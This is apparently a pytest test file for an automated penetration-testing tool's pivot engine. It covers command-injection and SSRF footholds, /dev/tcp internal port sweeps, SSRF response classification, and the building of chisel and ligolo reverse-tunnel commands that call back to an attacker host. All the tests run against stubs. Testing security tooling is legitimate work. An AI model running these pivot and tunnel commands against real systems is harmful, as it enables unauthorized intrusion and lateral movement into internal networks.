"""Deterministic deep-pivot engine + tool (mcp_server.pivot / pivot()).

Covers the three foothold classes the orchestration was missing:
  1. RCE + egress      → tunnel_up (chisel) stand-up + poll-verify
  2. RCE egress-filt.  → blind_recon /dev/tcp sweep parse
  3. SSRF-only         → ssrf_scan classify + reach crediting

The engine takes its HTTP sender / Kali runner as arguments, so every test here runs the
full logic against stubs — nothing touches a real container or target.
"""
import json

import pytest

from core import netextract
from core.session import host_reach
import core.session as scan_session
import core.wishlist as wl
from core.session import surface_ledger as ledger
from mcp_server import pivot as engine
from mcp_server.pivot.engine import _ssrf_mapping
from mcp_server.pivot.reach import probe_verdict
from mcp_server.pivot_tools import pivot


# ── foothold parsing / validation ────────────────────────────────────────────────

def test_parse_foothold_http_cmd_ok():
    fh = engine.parse_foothold({"kind": "http_cmd",
                                "request": {"method": "post", "url": "http://t/run?c={{CMD}}"}})
    assert fh.kind == "http_cmd" and fh.request["method"] == "POST"
    assert "CMD" in fh.placeholders()


def test_parse_foothold_http_ssrf_ok():
    fh = engine.parse_foothold({"kind": "http_ssrf",
                                "request": {"url": "http://t/fetch?url={{URL}}"}})
    assert fh.kind == "http_ssrf" and "URL" in fh.placeholders()


def test_parse_foothold_rejects_unknown_kind():
    with pytest.raises(ValueError, match="kind"):
        engine.parse_foothold({"kind": "ftp", "request": {"url": "http://t/"}})


def test_parse_foothold_http_cmd_requires_cmd_placeholder():
    with pytest.raises(ValueError, match="CMD"):
        engine.parse_foothold({"kind": "http_cmd", "request": {"url": "http://t/run"}})


def test_parse_foothold_http_ssrf_requires_target_placeholder():
    with pytest.raises(ValueError, match="URL"):
        engine.parse_foothold({"kind": "http_ssrf", "request": {"url": "http://t/fetch"}})


def test_parse_foothold_requires_url():
    with pytest.raises(ValueError, match="url"):
        engine.parse_foothold({"kind": "http_cmd", "request": {}})


# ── placeholder substitution ──────────────────────────────────────────────────────

def test_render_url_encodes_url_field_but_not_body():
    req = {"method": "POST", "url": "http://t/run?c={{CMD}}",
           "headers": {"X-Cmd": "{{CMD}}"}, "body": "payload={{CMD}}"}
    out = engine.render_request(req, {"CMD": "id; whoami"})
    assert "id%3B%20whoami" in out["url"]          # url-encoded in the URL field
    assert out["body"] == "payload=id; whoami"     # raw in the body
    assert out["headers"]["X-Cmd"] == "id; whoami"  # raw in headers


def test_render_form_body_percent_encodes_substitution():
    # regression: the chisel-client command's `2>&1 & echo` must not break the
    # x-www-form-urlencoded framing (the live-test bug — & split the field).
    from urllib.parse import parse_qs
    req = {"method": "POST", "url": "http://t/run",
           "headers": {"Content-Type": "application/x-www-form-urlencoded"},
           "body": "cmd={{CMD}}"}
    cmd = "chisel client h:8080 R:1080:socks > /dev/null 2>&1 & echo OK"
    out = engine.render_request(req, {"CMD": cmd})
    assert "%26" in out["body"]                       # & was percent-encoded
    assert parse_qs(out["body"])["cmd"][0] == cmd      # recovers the WHOLE command intact


def test_render_json_body_escapes_substitution():
    req = {"method": "POST", "url": "http://t/fetch",
           "headers": {"Content-Type": "application/json"},
           "body": "{\"url\": \"{{URL}}\"}"}
    out = engine.render_request(req, {"URL": 'http://10.0.0.5/?a="x"&b=1'})
    assert json.loads(out["body"])["url"] == 'http://10.0.0.5/?a="x"&b=1'  # still valid JSON


def test_ssrf_mapping_fills_all_placeholders():
    m = _ssrf_mapping("10.0.0.5", 6379)
    assert m["TARGET"] == "10.0.0.5:6379" and m["HOST"] == "10.0.0.5"
    assert m["PORT"] == "6379" and m["URL"] == "http://10.0.0.5:6379/"


# ── class 2: blind recon command + parse ────────────────────────────────────────────

def test_build_blind_recon_cmd_has_hosts_ports_markers():
    cmd = engine.build_blind_recon_cmd(["10.0.0.5", "10.0.0.6"], [6379, 5432])
    assert "10.0.0.5" in cmd and "6379" in cmd and "/dev/tcp" in cmd
    assert "PIVOTOPEN" in cmd and "PIVOTTIMEOUT" in cmd and "PIVOTREFUSED" in cmd


def test_build_blind_recon_cmd_rejects_empty():
    with pytest.raises(ValueError):
        engine.build_blind_recon_cmd([], [80])
    with pytest.raises(ValueError):
        engine.build_blind_recon_cmd(["10.0.0.5"], ["notaport"])


def test_parse_blind_recon_reached_logic():
    out = ("noise\nPIVOTOPEN 10.0.0.5:6379\nPIVOTREFUSED 10.0.0.5:22\n"
           "PIVOTTIMEOUT 10.0.0.9:6379\nPIVOTTIMEOUT 10.0.0.9:22\n"
           "PIVOTREFUSED 10.0.0.6:6379\n")
    res = engine.parse_blind_recon(out)
    assert res["10.0.0.5"]["reached"] is True and res["10.0.0.5"]["open"] == [6379]
    assert res["10.0.0.6"]["reached"] is True       # a bare RST (refused) proves reach
    assert res["10.0.0.9"]["reached"] is False       # all timeouts ⇒ dead-end


# ── class 3: SSRF classification ──────────────────────────────────────────────────

def test_classify_ssrf_open_closed_filtered():
    assert engine.classify_ssrf({"status": 200, "body": "redis PONG"}, timeout_s=15) == "open"
    assert engine.classify_ssrf({"status": 0, "body": "", "error": "connection refused"},
                                timeout_s=15) == "closed"
    assert engine.classify_ssrf({"status": 0, "body": "", "error": "connection timed out"},
                                timeout_s=15) == "filtered"
    assert engine.classify_ssrf({"status": 0, "body": ""}, timeout_s=15) == "error"


def test_classify_ssrf_elapsed_is_filtered():
    assert engine.classify_ssrf({"status": 200, "body": "x", "elapsed": 14.5},
                                timeout_s=15) == "filtered"


def test_classify_ssrf_baseline_differential():
    baseline = {"status": 200, "body": "CANT CONNECT TO HOST"}
    # same status + near-identical body length as the known-closed baseline ⇒ no signal: the
    # wrapper answers the same for a host that does not exist.
    v = engine.classify_ssrf({"status": 200, "body": "CANT CONNECT TO PORT"},
                             timeout_s=15, baseline=baseline)
    assert v == "error"


# ── exec_cmd / blind_recon / ssrf_scan (async, stubbed senders) ─────────────────────

def _sender_returning(body="", status=200, error=None):
    """A stub engine sender (http_probe-shaped) that always returns the same response."""
    async def _sender(method="GET", url="", headers=None, body=None, timeout_s=20):
        return {"status": status, "headers": {}, "body": _sender.reply, "error": error}
    _sender.reply = body
    return _sender


async def test_exec_cmd_extracts_stdout():
    fh = engine.parse_foothold({"kind": "http_cmd", "request": {"url": "http://t/run?c={{CMD}}"},
                                "extract": r"<out>(.*?)</out>"})
    sender = _sender_returning(body="junk<out>uid=0(root)</out>junk")
    res = await engine.exec_cmd(fh, "id", sender=sender)
    assert res["stdout"] == "uid=0(root)" and res["status"] == 200


async def test_blind_recon_end_to_end():
    fh = engine.parse_foothold({"kind": "http_cmd", "request": {"url": "http://t/run?c={{CMD}}"}})
    sender = _sender_returning(body="PIVOTOPEN 10.0.0.5:6379\nPIVOTTIMEOUT 10.0.0.9:6379\n")
    res = await engine.blind_recon(fh, ["10.0.0.5", "10.0.0.9"], [6379], sender=sender)
    assert res["results"]["10.0.0.5"]["reached"] is True
    assert res["results"]["10.0.0.9"]["reached"] is False


async def test_ssrf_scan_per_host_classification():
    fh = engine.parse_foothold({"kind": "http_ssrf", "request": {"url": "http://t/fetch?url={{URL}}"}})

    async def sender(method="GET", url="", headers=None, body=None, timeout_s=20):
        if "10.0.0.5" in url:            # the URL-encoded internal URL keeps the dotted-quad
            return {"status": 200, "body": "PONG"}
        return {"status": 0, "body": "", "error": "connection timed out"}

    res = await engine.ssrf_scan(fh, ["10.0.0.5", "10.0.0.9"], [6379], sender=sender)
    assert res["results"]["10.0.0.5"]["reached"] is True
    assert res["results"]["10.0.0.9"]["reached"] is False
    assert res["probes"] == 2


# ── class 1: tunnel command generators + orchestration ──────────────────────────────

def test_chisel_commands():
    srv = engine.chisel_server_cmd(8080, 1080)
    cli = engine.chisel_client_cmd("10.9.9.9:8080", 8080, 1080)
    assert "chisel server -p 8080 --reverse" in srv and "PIVOT_SRV_PID" in srv
    assert "chisel client 10.9.9.9:8080 R:1080:socks" in cli
    # both must fully detach stdin so a backgrounded proc can't wedge the exec channel
    assert "< /dev/null" in srv and "< /dev/null" in cli


def test_ligolo_commands_shape():
    lig = engine.ligolo_commands("10.9.9.9")
    assert "ligolo-proxy" in lig["kali_setup"] and "ligolo-agent" in lig["target_agent"]


async def test_tunnel_up_requires_callback():
    fh = engine.parse_foothold({"kind": "http_cmd", "request": {"url": "http://t/run?c={{CMD}}"}})
    with pytest.raises(ValueError, match="callback"):
        await engine.tunnel_up(fh, kali_runner=None, sender=None, callback="")


async def test_tunnel_up_confirms_socks_live():
    fh = engine.parse_foothold({"kind": "http_cmd", "request": {"url": "http://t/run?c={{CMD}}"}})

    async def kali(command, timeout=20):
        if "chisel server" in command:
            return "PIVOT_SRV_PID 4242"
        if "ss -ltn" in command:
            return "LISTEN 0 128 127.0.0.1:1080 ... PIVOT_SOCKS_UP"
        return ""

    async def sender(method="GET", url="", headers=None, body=None, timeout_s=20):
        return {"status": 200, "body": "PIVOT_CLIENT_LAUNCHED"}

    res = await engine.tunnel_up(fh, kali_runner=kali, sender=sender, callback="10.9.9.9")
    assert res["ok"] is True and res["proxy"] == "socks5://127.0.0.1:1080"
    assert res["client"]["launched"] is True and res["server"]["pid"] == "4242"


async def test_tunnel_up_fails_when_socks_never_listens():
    fh = engine.parse_foothold({"kind": "http_cmd", "request": {"url": "http://t/run?c={{CMD}}"}})

    async def kali(command, timeout=20):
        return "PIVOT_SRV_PID 1" if "chisel server" in command else "PIVOT_SOCKS_DOWN"

    async def sender(method="GET", url="", headers=None, body=None, timeout_s=20):
        return {"status": 200, "body": "PIVOT_CLIENT_LAUNCHED"}

    res = await engine.tunnel_up(fh, kali_runner=kali, sender=sender, callback="10.9.9.9", timeout_s=4)
    assert res["ok"] is False and res["proxy"] is None


async def test_tunnel_up_ligolo_returns_recipe_not_success():
    fh = engine.parse_foothold({"kind": "http_cmd", "request": {"url": "http://t/run?c={{CMD}}"}})
    res = await engine.tunnel_up(fh, kali_runner=None, sender=None, callback="10.9.9.9",
                                 transport="ligolo")
    assert res["ok"] is False and res["transport"] == "ligolo" and "commands" in res


def test_chisel_teardown_cmd_is_anchored():
    # regression: pkill -f must NOT match the teardown command's own cmdline (which contains
    # 'chisel server -p 8080') and kill itself before echoing — anchor with ^chisel.
    cmd = engine.chisel_teardown_cmd(8080)
    assert cmd.count("chisel") == 1 and "'^chisel server -p 8080'" in cmd
    import re as _re
    # the pattern anchors to start-of-cmdline, so a 'bash -c <...>' or 'pkill -f <...>' wrapper
    # (which does not START with 'chisel') is not matched by it.
    assert _re.match(r"^chisel server -p 8080", "bash -c " + cmd) is None


async def test_tunnel_down_is_fail_soft():
    async def kali(command, timeout=20):
        return "PIVOT_TEARDOWN_DONE"
    res = await engine.tunnel_down(kali_runner=kali)
    assert res["ok"] is True


# ── dead-end classification helper ──────────────────────────────────────────────────

def test_probe_verdict():
    assert probe_verdict({"reached": False, "timeout": [22], "open": []}) == "dead_end"
    assert probe_verdict({"reached": False, "filtered": [22]}) == "dead_end"
    assert probe_verdict({"reached": True, "timeout": [22]}) == "reached"      # reached wins
    assert probe_verdict({"reached": False, "error": [22]}) == "unknown"       # template error, not dead-end
    assert probe_verdict({"reached": False}) == "unknown"                      # no evidence either way


def test_host_in_collision_net():
    assert netextract.in_smith_network("172.20.0.2") is True
    assert netextract.in_smith_network("172.19.0.5:5000") is True
    assert netextract.in_smith_network("10.150.0.158") is False


# ── dispatcher: gate + reach crediting ──────────────────────────────────────────────

@pytest.fixture
def danger_session(tmp_path, monkeypatch):
    monkeypatch.setattr(scan_session, "_SESSION_FILE", tmp_path / "session.json")
    import core.steering as _steering
    monkeypatch.setattr(_steering, "_STEERING_FILE", tmp_path / "steering_queue.json")
    monkeypatch.setattr(wl, "_WISHLIST_FILE", tmp_path / "wishlist.json")
    # keep the artifact write off disk
    import mcp_server.scan_engine.artifacts as _art
    monkeypatch.setattr(_art, "store_artifact", lambda tool, raw: f"{tool}_test")
    scan_session._current = None
    scan_session.start("http://perimeter.test:30081", depth="danger")
    yield
    scan_session._current = None


@pytest.fixture
def normal_session(tmp_path, monkeypatch):
    monkeypatch.setattr(scan_session, "_SESSION_FILE", tmp_path / "session.json")
    monkeypatch.setattr(wl, "_WISHLIST_FILE", tmp_path / "wishlist.json")
    scan_session._current = None
    scan_session.start("http://perimeter.test:30081", depth="thorough")
    yield
    scan_session._current = None


async def test_pivot_gated_off_on_normal_scan(normal_session):
    out = json.loads(await pivot("ssrf_scan", options={
        "foothold": {"kind": "http_ssrf", "request": {"url": "http://t/fetch?url={{URL}}"}},
        "hosts": ["10.150.0.158"], "ports": [6379]}))
    assert out["status"] == "SKIPPED" and "deep-pivot" in out["reason"]


async def test_pivot_validation_error_is_returned_not_raised(danger_session):
    out = json.loads(await pivot("ssrf_scan", options={
        "foothold": {"kind": "http_ssrf", "request": {}}, "hosts": ["10.150.0.158"]}))
    assert "error" in out and "url" in out["error"]


async def test_pivot_ssrf_scan_credits_reach(danger_session, monkeypatch):

    async def stub_probe(url, method="GET", headers=None, body=None, timeout_s=20):
        if "10.150.0.158" in url:
            return {"status": 200, "headers": {}, "body": "redis PONG"}
        return {"status": 0, "headers": {}, "body": "", "error": "connection timed out"}

    monkeypatch.setattr("mcp_server.pivot_tools.http_probe", stub_probe)

    out = json.loads(await pivot("ssrf_scan", options={
        "foothold": {"kind": "http_ssrf", "request": {"url": "http://perimeter.test/fetch?url={{URL}}"}},
        "hosts": ["10.150.0.158", "10.150.0.99"], "ports": [6379]}))

    assert "10.150.0.158" in out["credited"]["reached"]
    assert "10.150.0.99" in out["credited"]["dead_end"]
    # the reached host flips pivot_reachable → the deep-pivot completion blocker can drain
    assert host_reach.route_exists(scan_session.get()) is True
    assert "10.150.0.158" not in host_reach.pending()  # covered, no longer owed a scan


async def test_pivot_status_reports_reachability(danger_session, monkeypatch):
    out = json.loads(await pivot("status", options={}))
    assert out["deep_pivot_enabled"] is True and "internal_hosts_pending" in out


@pytest.mark.parametrize("error, verdict", [
    ("Failed to connect to 10.0.0.5 port 80: No route to host", "filtered"), ("Network is unreachable", "filtered"),
    ("Could not resolve host: redis", "error"), ("could not connect", "error"), ("Connection refused", "closed")])
def test_a_host_that_never_answered_is_not_reached(error, verdict):
    assert engine.classify_ssrf({"status": 200, "body": error}, timeout_s=15) == verdict


def test_blind_recon_tells_a_refusal_from_no_route():
    res = engine.parse_blind_recon("PIVOTNOROUTE 10.0.0.5:22\nPIVOTERROR nosuch:22\n")
    assert not res["10.0.0.5"]["reached"] and not res["nosuch"]["reached"]
    assert probe_verdict(res["10.0.0.5"]) == "dead_end" and probe_verdict(res["nosuch"]) == "unknown"


@pytest.mark.parametrize("body", ["12 filtered results", "Session timeout: 30 minutes", "How name resolution works"])
def test_a_live_page_is_open_whatever_words_it_uses(body):
    assert engine.classify_ssrf({"status": 200, "body": body}, timeout_s=15) == "open"


@pytest.mark.parametrize("body, verdict", [
    ("dial tcp 10.0.0.5:80: i/o timeout", "filtered"), ('{"error":"timeout of 5000ms exceeded"}', "filtered"),
    ("Timeout was reached", "filtered"), ("context deadline exceeded (Client.Timeout exceeded)", "filtered"),
    ("timeout", "filtered"), ("10.0.0.5 refused to connect.", "closed")])
@pytest.mark.parametrize("status", [200, 400])
def test_a_fetchers_own_error_is_not_an_answer(body, verdict, status):
    assert engine.classify_ssrf({"status": status, "body": body}, timeout_s=15) == verdict
